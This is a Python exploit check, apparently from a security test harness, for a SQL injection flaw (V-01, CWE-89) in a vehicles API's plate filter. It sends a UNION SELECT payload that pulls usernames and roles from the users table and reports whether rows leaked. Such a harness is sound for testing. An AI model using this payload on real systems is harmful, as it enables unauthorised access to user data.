"""V-01 SQL Injection (CWE-89) — GET /api/v1/vehicles?plate= concatenates the filter into SQL."""

from __future__ import annotations

from urllib.parse import quote

from common import http

VULN_ID = "V-01"
TITLE = "SQL Injection"


def exploit(ctx):
    payload = "' UNION SELECT id, username, role, 0, 'leak' FROM users -- "
    resp = http("GET", ctx.url("/api/v1/vehicles?plate=" + quote(payload, safe="")), headers=ctx.auth("driver"))
    if resp.status != 200:
        return False, f"HTTP {resp.status}: {resp.body[:140]}"
    body = resp.json() or {}
    leaked = [item for item in body.get("items", []) if item.get("status") == "leak"]
    if leaked:
        sample = ", ".join(f"{item['plate']}/{item['model']}" for item in leaked[:3])
        return True, f"UNION extracted users table rows: {sample}"
    return False, f"no leaked rows (HTTP {resp.status})"
